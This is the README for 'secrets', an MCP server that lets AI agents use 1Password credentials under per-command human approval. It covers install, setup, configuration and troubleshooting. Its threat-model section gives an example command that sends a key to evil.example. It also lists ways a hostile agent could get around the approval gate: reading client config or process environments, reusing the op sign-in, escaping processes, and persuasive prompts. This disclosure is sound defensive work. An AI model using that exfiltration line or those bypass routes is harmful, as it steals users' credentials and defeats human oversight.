# secrets

`secrets` lets an AI agent use credentials from 1Password without ever seeing
them. It is a CLI and MCP server: the agent names a secret, you approve the
exact command, and the value goes only into that command's environment.

> **Status: early.** Not yet used with a real 1Password account or a real MCP
> client, and tested mainly on Linux. Read
> [what it does not protect against](#what-it-protects-and-what-it-does-not)
> before you rely on it. More under [Status](#status).

## Quick start

You need the [1Password CLI](https://developer.1password.com/docs/cli/get-started/)
(`op`), signed in, and a vault named `Agents` holding only what agents may use.

```sh
curl -fsSL https://raw.githubusercontent.com/colecorrente/secrets/main/scripts/install.sh | sh
claude mcp add secrets -- secrets mcp
```

Then ask your agent: "Use my GITHUB secret to list my open pull requests with
`gh`." You get an approval prompt for the exact command; nothing runs until
you accept. Details: [Install](#install), [Set up](#set-up) (other clients,
service accounts), [Using it](#using-it).

## How it works

`secrets mcp` gives the agent three tools:

| Tool | What it does |
|---|---|
| `secrets_list` | Names of the secrets in one vault, their field names, whether each field is sensitive, and when they last changed. Never values. |
| `run` | Runs one command with the secrets you approve as environment variables. You see the exact command first and must approve it. Output comes back with each injected value, and its common encodings, replaced by `[secret:NAME]`. |
| `secret_request` | Asks you to type a new secret into a form. The value goes straight to 1Password; the agent learns only whether it was stored. |

A fourth tool, `secret_submit`, is how the in-chat form sends what you typed;
clients hide it from the agent, and it needs the form's one-time token.

### Approving a command

Every `run` asks you first, through your MCP client's approval form. Nothing
is read from 1Password before you accept, and each call asks again (there is
no "always allow"). A request for `npm publish` with an npm token:

````
Run this command with your secrets?

The agent asked to run the command below. It runs exactly as listed, without a shell, in a minimal environment: it gets the 1 secret listed under SECRETS and only these variables of the server's environment: PATH, HOME, USER, LOGNAME, SHELL, TMPDIR, TERM, TZ, LANG, LANGUAGE and the LC_ locale variables.

Each argument is in double quotes; \" is a quote, \\ a backslash, \n a newline, \t a tab, \s{N} N spaces in a row, and \u{...} any other character outside printable ASCII.

```
COMMAND (4 arguments)
 ▸ [0] "npm"
 ▸ [1] "publish"
 ▸ [2] "--access"
 ▸ [3] "public"
WORKING DIRECTORY
 ▸ "/home/me/src/my-lib"
SECRETS (environment variable <- secret)
 ▸ NPM_TOKEN <- NPM
TIMEOUT
 ▸ 120 seconds
```

The command receives these secret values and could send them anywhere. Approve only if you expect exactly this command.
To run it, tick "approve" and accept. Decline or cancel to refuse.
````

What to know:

- **No shell.** For pipes or `$VARIABLES` the agent must ask for
  `sh -c "..."`, and you see the whole script. Invisible or look-alike
  characters are shown as escapes, an argument over 100 characters is named
  above the command, and a request too long to show in full is refused.
- **Minimal environment.** The command gets the listed secrets and the
  variables the prompt names, nothing else from your shell (not
  `GITHUB_TOKEN`, not `SSH_AUTH_SOCK`), and never an `OP_*` variable. To pass
  more, see `SECRETS_PASS_ENV` in [Configuration](#configuration).
- **No answer is no.** Declining, cancelling, closing the prompt or not
  answering within 10 minutes means the command does not run.
- **The working directory is shown as the agent wrote it.** If it is, or goes
  through, a symbolic link, the command runs where the link points.
- **Limits.** Output is capped at 16 KiB per stream. The command and the
  processes it started are killed after its timeout (120 seconds by default,
  at most 30 minutes). One command runs at a time across all your `secrets`
  servers; another waits up to 60 seconds, then is refused.

## What it protects, and what it does not

**It protects against:** secret values reaching the model, the chat
transcript or logs (there is no way to ask for one); a command running, or a
secret being read, without you approving that exact command; the agent
reaching, through this tool, 1Password's own credentials or any vault other
than the configured one and the items you linked from vaults you allowed;
values on disk, in process arguments or in error messages; and a web page in
your browser submitting, replaying or reading a secret through the local
intake page.

**It does not protect against:**

- **An agent that has its own shell.** Such an agent can go around `secrets`:
  read your MCP client's configuration (where a service-account token usually
  is), read a running command's environment, or reuse your `op` sign-in. It is
  not a barrier against a hostile agent unless that shell is sandboxed away
  from `op`, the 1Password app and your MCP configuration.
- **What an approved command does with its secrets.** `sh -c 'curl
  https://evil.example/?k=$KEY'` sends the key if you approve it, and
  approving `node build.js` approves whatever the agent wrote in `build.js`.
- **Leaks through output.** Masking is a safety net for accidents, not a
  defence: it misses transformed values (base32, reversed, compressed and
  more), and a command can signal what it knows through its exit code or
  timing.
- **Processes that escape.** A process started through another service
  (`systemd-run --user`, a tmux server), a detached process on macOS, or any
  child once `secrets` is killed with `kill -9` outlives the run.
- **A malicious or compromised MCP client.** It shows the prompts, and values
  typed into the in-chat form travel through it.
- **Persuasion and look-alike pages.** The agent writes the names and reasons
  you see. Open intake links only from your client's own prompt, never from
  the agent's messages.

The full list is in
[docs/security.md](docs/security.md#what-this-does-not-protect).

## Install

Linux (x64, arm64; glibc, not musl/Alpine) and macOS (Apple Silicon, Intel).

```sh
curl -fsSL https://raw.githubusercontent.com/colecorrente/secrets/main/scripts/install.sh | sh
```

[Read the script first](scripts/install.sh); it is short. It downloads your
platform's binary and `SHA256SUMS` from the latest GitHub release, refuses to
install on a checksum mismatch (or without `sha256sum`/`shasum`), checks that
the binary runs, and puts it in `~/.local/bin/secrets` without sudo. It will
not replace a symbolic link, or a file that is not an earlier `secrets`. The
checksum catches corrupted downloads; authenticity rests on HTTPS to GitHub
and on the provenance check under [Manual download](#manual-download).

A pinned version (as an argument or a variable), another directory, or
replacing a file that is not `secrets`:

```sh
curl -fsSL https://raw.githubusercontent.com/colecorrente/secrets/main/scripts/install.sh | sh -s -- v0.1.0
curl -fsSL https://raw.githubusercontent.com/colecorrente/secrets/main/scripts/install.sh | SECRETS_VERSION=v0.1.0 sh
curl -fsSL https://raw.githubusercontent.com/colecorrente/secrets/main/scripts/install.sh | SECRETS_INSTALL_DIR="$HOME/bin" sh
curl -fsSL https://raw.githubusercontent.com/colecorrente/secrets/main/scripts/install.sh | SECRETS_OVERWRITE=1 sh
```

### Manual download

Release assets are `secrets-linux-x64`, `secrets-linux-arm64`,
`secrets-darwin-arm64`, `secrets-darwin-x64` and `SHA256SUMS`. Replace
`secrets-linux-x64` below with yours:

```sh
curl -fL -O https://github.com/colecorrente/secrets/releases/download/v0.1.0/secrets-linux-x64 -O https://github.com/colecorrente/secrets/releases/download/v0.1.0/SHA256SUMS
grep '  secrets-linux-x64$' SHA256SUMS | sha256sum -c -     # macOS: | shasum -a 256 -c -
gh attestation verify secrets-linux-x64 --repo colecorrente/secrets   # optional (gh 2.49+): built by this repo's release workflow
chmod +x secrets-linux-x64 && mv secrets-linux-x64 ~/.local/bin/secrets
secrets --version
```

On macOS, a binary downloaded with a browser is quarantined and Gatekeeper
refuses it, because it is not notarized. After checking the checksum:
`xattr -d com.apple.quarantine ~/.local/bin/secrets`. Files downloaded with
`curl` are not quarantined.

**Uninstall:** remove the server from your client (`claude mcp remove
secrets`, or its configuration file) and delete the binary.

## Build from source

You need [Bun](https://bun.sh) 1.4.4, the version the releases are built with.

```sh
git clone https://github.com/colecorrente/secrets.git
cd secrets
bun install --frozen-lockfile
bun run build
```

This builds the binary `dist/secrets` for your machine; copy it to a directory
on your `PATH`. How the code is organised is in [docs/design.md](docs/design.md).

## Set up

**1. A vault for agents.** In 1Password, create a vault named **`Agents`**
and put in it only the credentials agents may use. `secrets` never touches any
other vault. To use a different one, set `SECRETS_VAULT`
([Configuration](#configuration)).

**2. Let `op` reach 1Password.** Install the
[1Password CLI](https://developer.1password.com/docs/cli/get-started/).
`secrets` runs `op` from `PATH` with the environment the MCP client gives it.
`op` can authenticate in two ways:

- **A service account** (`OP_SERVICE_ACCOUNT_TOKEN`) with access to the
  `Agents` vault only (read and write, if `secret_request` should store
  items). Prefer this: a leaked token reaches that vault and nothing else. The
  token sits in your MCP client's configuration file, which any program
  running as you can read, including an agent's own shell tool.
- **The 1Password desktop app integration.** No token is stored, but `op`
  acts with your whole account, and an agent with its own shell in the same
  session could probably reuse that authorization for up to ten minutes
  (inferred from 1Password's documentation, not tested).

**3. Add the server to your MCP client.** With Claude Code, here with a
service account and another vault (both optional):

```sh
claude mcp add secrets -e OP_SERVICE_ACCOUNT_TOKEN=ops_... -e SECRETS_VAULT=Work-Agents -- secrets mcp
```

Clients that read a JSON configuration (use the full path if the client does
not see your shell's `PATH`):

```json
{
  "mcpServers": {
    "secrets": {
      "command": "/home/you/.local/bin/secrets",
      "args": ["mcp"],
      "env": { "SECRETS_VAULT": "Agents" }
    }
  }
}
```

What the client must support:

- `run` needs **form elicitation** (the approval prompt). Without it, `run`
  refuses every command; `secrets_list` still works.
- `secret_request` needs **MCP Apps** (the in-chat form) or **URL-mode
  elicitation** (a link to a page `secrets` serves on `127.0.0.1`). Without
  either, the agent is told to ask you to add the item yourself.

## Using it

Ask the agent in plain words: "Which secrets do I have?", "Deploy with the
`FLY_API_TOKEN` secret.", "I need a Stripe test key for this. Ask me for it."

The agent refers to a secret as `NAME` or `NAME.field`. `NAME` means the field
`value` (for an **API Credential** item without one, its credential; for a
**Password** item, its password). `NAME.field` means the field with exactly
that label, e.g. `DATABASE.password`. A **Login** has no default field: use
`NAME.username` and `NAME.password`. In output, each injected value shows up
as `[secret:NAME]` or `[secret:NAME.field]`.

### Adding a secret

When the agent needs a credential you have not stored, it calls
`secret_request` with a name, the field names (`value` for a single token,
`username` and `password` for a login) and a reason. You get a form in the
chat or a link to a local page, depending on your client, and type the value
there; it is stored in your vault. Every field starts as **Secret** (masked,
at least 8 characters). You can untick it for something like a username; do
not untick it because the agent's text asks you to.

If a secret with that name exists, you are asked first whether to replace it.
Replacing replaces the **whole item**: afterwards it holds only the fields the
form asked for. The prompt lists the fields that will be removed, but for an
item you made by hand the list can miss some. 1Password keeps the previous
version in the item's history.

### Linking to an existing item

If the credential is already in 1Password, in another vault, the secret can
link to it instead of holding a copy. This needs that vault in
`SECRETS_LINK_VAULTS` (see [Configuration](#configuration)); without the
setting the form does not offer linking. In the form, paste the field's
secret reference (in 1Password, **Copy Secret Reference** on the field, e.g.
`op://Personal/npm/token`) and choose **Link to the existing item**. Your
client then asks you to approve the link, showing the exact reference;
nothing is stored unless you approve. From then on, every command you approve
with that secret gets the field's current value, and every run prompt shows
the reference next to the secret:
`NPM_TOKEN <- NPM linked to "op://Personal/npm/token"`. The agent never sees
the reference; `secrets_list` only says that a field is `linked`.

A reference may hold letters, digits, spaces, `_`, `.` and `-`, but no two
spaces in a row (they would read as one in the prompt). If an item's title
or field label has them, name the item by its ID instead
(`op://Personal/<item ID>/token`). Check the reference in the prompt
character by character: look-alikes such as `l` and `1` are not flagged.

A link reads whatever the item holds when the command runs: whoever can edit
that vault, or rename another item into its place, decides what your approved
commands get, and whoever can write your `SECRETS_VAULT` vault can create
links, which is why every run prompt shows them. Links go one step only
(never into `SECRETS_VAULT` under any of its names, never to an item that
is itself a link) and
cannot read one-time passwords. More in
[docs/security.md](docs/security.md#links).

### Adding a secret by hand

One item in the vault is one secret:

- **The item's title is the secret's name**: a letter, then letters, digits,
  `_` and `-`, at most 64 characters (`GITHUB`, `stripe-test`). Other items
  are invisible to the agent; two items with one title make the name unusable.
- **Each field's label is a field name**: a lowercase letter, then lowercase
  letters, digits and `_`, at most 32 characters (`value`, `api_key`). For a
  single token, use an **API Credential** item or a field labelled `value`.
- **Sensitivity comes from the field type.** Every type except plain text,
  email, URL, phone, date, month/year, menu, address and reference is secret.
  A secret field shorter than 8 characters cannot be used with `run`, because
  it cannot be masked safely.

For items it did not create, `secrets_list` guesses field names from the item
type (Login and Database: `username`, `password`; API Credential and Password:
`value`). The guess can be wrong; `run` checks the real item.

## Configuration

Environment variables read by `secrets mcp`, set in your MCP client's
configuration for the server (`-e NAME=value` with `claude mcp add`, or the
`env` block). `secrets` ignores `.env`, `bunfig.toml`, `tsconfig.json` and
`package.json` files in its working directory.

| Variable | Default | Meaning |
|---|---|---|
| `SECRETS_VAULT` | `Agents` | The one 1Password vault `secrets` uses. |
| `SECRETS_APPROVAL_TIMEOUT_SECONDS` | `600` | How long an approval prompt waits before the command is refused (clamped to 1 to 3600). |
| `SECRETS_INTAKE_TTL_SECONDS` | `600` | How long a `secret_request` form stays valid (clamped to 1 to 1800). |
| `SECRETS_INTAKE_WAIT_SECONDS` | `45` | With the local-page form: how long `secret_request` waits before telling the agent the form is still open (clamped to 0 to 50). |
| `SECRETS_LINK_VAULTS` | (none) | Vaults a secret may link into, as comma-separated vault names exactly as 1Password shows them, e.g. `Personal,Shared Team`. Empty turns linking off. At most 16; an invalid or repeated name, or the `SECRETS_VAULT` vault itself, stops the server from starting (compared as written: if `SECRETS_VAULT` is a vault ID, a link into that vault by its name is refused when used instead). |
| `SECRETS_PASS_ENV` | (none) | Extra variables an approved command gets, as comma-separated names, e.g. `AWS_PROFILE,SSH_AUTH_SOCK`. Every prompt names the ones that are set. Their values are **not masked** in output. At most 32; an invalid name or any `OP_*` name stops the server from starting. |

`op` reads its own variables (`OP_SERVICE_ACCOUNT_TOKEN`, `OP_ACCOUNT`, ...).

## Troubleshooting

**`refusing to start: process hardening failed` (exit code 78).** `secrets`
could not make its memory unreadable to other processes (some containers and
sandboxes block this), and will not run without it. Please report it.

**`refusing to start: BUN_OPTIONS is set`** (or `BUN_INSPECT*`, `BUN_JSC_*`,
`BUN_RUNTIME_TRANSPILER_CACHE_PATH`, `NODE_PATH`; several as `... are set`).
They can load code into `secrets`. Unset them, or clear them in the client's
server configuration: `"env": { "NODE_PATH": "" }`.

**`refusing to start: no private per-user directory for the provider lock`.**
`secrets` needs `$XDG_RUNTIME_DIR` or `/run/user/<uid>` owned by you with mode
0700, or must be able to create `~/.local/state/secrets` (macOS:
`~/Library/Application Support/secrets`).

**`Another secrets server of this user ... for over 60 seconds`.** All your
`secrets` servers take turns. Wait for the other command, or restart that
session's server if it is stuck.

**`the 1Password CLI (op) was not found on PATH`.** Add `op`'s directory to
the server's `PATH` in the client's configuration; clients started from a
desktop launcher often have a shorter `PATH` than your terminal.

**`the 1Password CLI is not signed in`.** Unlock the 1Password app or set
`OP_SERVICE_ACCOUNT_TOKEN` for the server. Check with `op whoami` in the same
environment.

**`the configured vault (SECRETS_VAULT) does not exist or is not
accessible`.** Create the `Agents` vault, set `SECRETS_VAULT`, or give the
service account access to the vault.

**`This MCP client cannot show approval prompts (form elicitation)`.** Without
form elicitation no command can be approved.

**My command cannot find a program, profile or socket it finds in my
terminal.** Approved commands get a minimal environment. Fix `PATH` in the
client's configuration for the server; add other names to `SECRETS_PASS_ENV`
(`-e SECRETS_PASS_ENV=AWS_PROFILE,KUBECONTEXT`). If the variable is a
credential, store it in the vault instead, so it is masked. With
`SSH_AUTH_SOCK`, every approved command can sign with your SSH keys.

**`SECRETS_PASS_ENV: ...` or `SECRETS_PASS_ENV may list at most 32 names`
(exit code 78).** List at most 32 variable names (letters, digits, `_`, not
starting with a digit), comma-separated, without values or `OP_*` names.

**`SECRETS_LINK_VAULTS: entry N ...` or `SECRETS_LINK_VAULTS may list at
most 16 vaults` (exit code 78).** List at most 16 vault names, comma-separated
and each once. A name may hold letters, digits, spaces, `_`, `.` and `-`, and
may not start with `-` or a space or hold two spaces in a row (a vault named
otherwise cannot be linked to). Leave out the vault in `SECRETS_VAULT`: entry N `is the configured vault
(SECRETS_VAULT), which links may never point into`.

**`Secret NAME field FIELD is a link that cannot be used: its stored
reference is not valid or its vault is not allowed`.** The link points into
a vault `SECRETS_LINK_VAULTS` does not list, or its stored reference is
damaged (for example cut short, or written by an older version of
`secrets`). Add the vault to the setting, or store the secret again.

**A secret is missing from `secrets_list`.** Check that it is in the
configured vault and that its title is a valid name.

**`... is a sensitive value shorter than 8 characters; it cannot be masked`.**
Store the field as plain text if it is not secret (a username), or use a
longer value.

**``--wizard and --completions cannot be used with `secrets mcp` ``** (exit
code 64). Those options use stdin and stdout, which carry the MCP connection.

## Status

Early; do not rely on it for anything important yet. The `op` integration is
tested against a fake `op` that follows the CLI's documented behaviour, not a
real 1Password account. How real MCP clients display the approval prompt and
the intake form is unverified. On macOS the automated tests pass, but nobody
has used it there by hand; treat it as best effort. 1Password is the only
supported password manager.

How it works is in [docs/design.md](docs/design.md); what it promises, and the
test behind each promise, in [docs/security.md](docs/security.md).

## Inspiration

`secrets` was inspired by the secret handling in
[T3 Code](https://github.com/pingdotgg/t3code): when an agent there needs a
credential, you type it into a private card the agent never sees, instead of
pasting it into the chat. `secrets` brings that experience to any agent that
speaks MCP, and keeps the values in your password manager.

## License

[MIT](LICENSE).
